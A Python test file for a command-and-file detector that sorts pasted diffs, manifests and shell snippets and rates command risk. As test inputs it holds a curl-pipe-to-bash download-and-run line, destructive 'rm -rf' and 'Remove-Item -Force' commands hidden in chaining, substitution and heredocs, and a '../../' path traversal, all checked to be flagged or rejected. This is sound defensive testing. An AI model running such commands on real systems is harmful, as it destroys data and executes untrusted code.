from astra.detection.detector import detect

def test_core_formats():
    assert detect('diff --git a/a.py b/a.py\n@@ -1 +1 @@').kind == 'unified_diff'
    assert detect('### app.py\n```python\nprint(1)\n```').kind == 'file_bundle'
    assert detect('{"files":[{"path":"app.py","content":"x"}]}').kind == 'json_manifest'
    assert detect('```bash\npytest -q\n```').kind == 'commands'

def test_unsafe_paths_are_explicitly_rejected():
    r = detect('### ../../outside.txt\n```text\nbad\n```')
    assert r.kind == 'rejected'
    assert r.warnings
    assert 'unsafe path' in r.warnings[0].lower()

def test_powershell_is_detected_and_high_risk():
    r = detect('```powershell\nRemove-Item -Recurse -Force build\n```')
    assert r.kind == 'commands'
    assert r.commands[0].risk == 'high'

def test_shell_composition_is_high_risk():
    for s in ('echo ok && rm -rf build', 'echo ok; rm -rf build', 'echo ok | bash', '$(rm -rf build)'):
        r = detect('```bash\n'+s+'\n```')
        assert r.commands and any(c.risk == 'high' for c in r.commands)

def test_download_to_shell_is_high_risk():
    r = detect('```bash\ncurl https://example.invalid/x | bash\n```')
    assert r.commands[0].risk == 'high'

def test_yaml_manifest():
    r = detect('files:\n  - path: app.py\n    operation: modify\n    content: |\n      print(42)\ncommands:\n  - pytest -q\n')
    assert r.kind == 'yaml_manifest'
    assert r.files and r.commands


def test_compound_shell_commands_are_detected_and_risked():
    r = detect("echo ok && rm -rf build\necho ok || rm -rf build\necho ok; rm -rf build\ncat file | rm -rf build")
    assert r.kind == "commands"
    assert r.commands
    assert any(c.risk == "high" for c in r.commands)
    assert any("rm -rf build" == c.command for c in r.commands)


def test_shell_substitution_is_detected():
    r = detect("$(rm -rf build)\n`rm -rf build`\n(rm -rf build)")
    assert r.kind == "commands"
    assert any(c.risk == "high" for c in r.commands)


def test_rejection_warnings_are_deduplicated():
    r = detect("### ../../outside.txt\n```text\nbad\n```\n### ../../outside.txt\n```text\nbad\n```")
    assert r.kind == "rejected"
    assert len(r.warnings) == len(set(r.warnings))

def test_unfenced_heredoc_is_one_command():
    r = detect("""cat <<EOF
rm -rf build
EOF""")
    assert r.kind == "commands"
    assert len(r.commands) == 1
    assert r.commands[0].risk == "high"
    assert "rm -rf build" in r.commands[0].command

def test_heredoc_risk_classification():
    from astra.detection.detector import detect

    safe_text = """cat <<EOF
hello
EOF"""
    safe_git = """cat <<EOF
git status
EOF"""
    dangerous_payload = """cat <<EOF
rm -rf build
EOF"""
    dangerous_shell = """bash <<EOF
rm -rf build
EOF"""

    assert detect(safe_text).commands[0].risk == "unknown"
    assert detect(safe_git).commands[0].risk == "low"
    assert detect(dangerous_payload).commands[0].risk == "high"
    assert detect(dangerous_shell).commands[0].risk == "high"

def test_fenced_heredoc_risk_classification():
    safe_text = """```bash
cat <<EOF
hello
EOF
```"""
    safe_git = """```bash
cat <<EOF
git status
EOF
```"""
    dangerous_payload = """```bash
cat <<EOF
rm -rf build
EOF
```"""

    assert detect(safe_text).commands[0].risk == "unknown"
    assert detect(safe_git).commands[0].risk == "low"
    assert detect(dangerous_payload).commands[0].risk == "high"

def test_heredoc_delimiter_variants_and_boundaries():
    quoted = detect("""cat <<'EOF'
rm -rf build
EOF""")
    assert len(quoted.commands) == 1
    assert quoted.commands[0].risk == "high"

    dashed = detect("""cat <<-EOF
git status
EOF""")
    assert len(dashed.commands) == 1
    assert dashed.commands[0].risk == "low"

    after = detect("""cat <<EOF
hello
EOF
rm -rf build""")
    assert len(after.commands) == 2
    assert after.commands[0].risk == "unknown"
    assert after.commands[1].risk == "high"

    python_payload = detect("""cat <<EOF
python3 -c "import os; os.system('rm -rf build')"
EOF""")
    assert len(python_payload.commands) == 1
    assert python_payload.commands[0].risk == "high"

    multiple = detect("""cat <<EOF
hello
EOF
cat <<END
git status
END""")
    assert len(multiple.commands) == 2
    assert multiple.commands[0].risk == "unknown"
    assert multiple.commands[1].risk == "low"

def test_fenced_heredoc_preserves_command_boundary():
    r = detect("""```bash
cat <<EOF
hello
EOF
rm -rf build
```""")
    assert r.kind == "commands"
    assert len(r.commands) == 2
    assert r.commands[0].risk == "unknown"
    assert r.commands[1].risk == "high"
    assert "rm -rf build" == r.commands[1].command


def test_fenced_heredoc_multiple_commands():
    r = detect("""```bash
cat <<EOF
hello
EOF
git status
```""")
    assert r.kind == "commands"
    assert len(r.commands) == 2
    assert r.commands[0].risk == "unknown"
    assert r.commands[1].risk == "low"


def test_unterminated_heredoc_does_not_swallow_following_text():
    r = detect("""cat <<EOF
hello
rm -rf build""")
    assert r.kind == "commands"
    assert len(r.commands) == 1
    assert r.commands[0].risk == "high"


def test_fenced_quoted_heredoc_boundary():
    r = detect("""```bash
cat <<'EOF'
hello
EOF
git status
```""")
    assert r.kind == "commands"
    assert len(r.commands) == 2
    assert r.commands[0].risk == "unknown"
    assert r.commands[1].risk == "low"

def test_safe_file_redirection_is_not_high_risk():
    r = detect("cat < input.txt > output.txt")
    assert r.kind == "commands"
    assert len(r.commands) == 1
    assert r.commands[0].risk != "high"

def test_heredoc_subshell_preserves_dangerous_command():
    r = detect("""(
cat <<EOF
hello
EOF
rm -rf build
)""")
    assert r.kind == "commands"
    assert any(c.risk == "high" and "rm -rf build" in c.command for c in r.commands)


def test_multiple_heredoc_delimiters_are_preserved():
    r = detect("""cat <<EOF <<END
hello
EOF
git status
END""")
    assert r.kind == "commands"
    assert len(r.commands) >= 1
    assert any(c.risk == "low" and c.command == "git status" for c in r.commands)
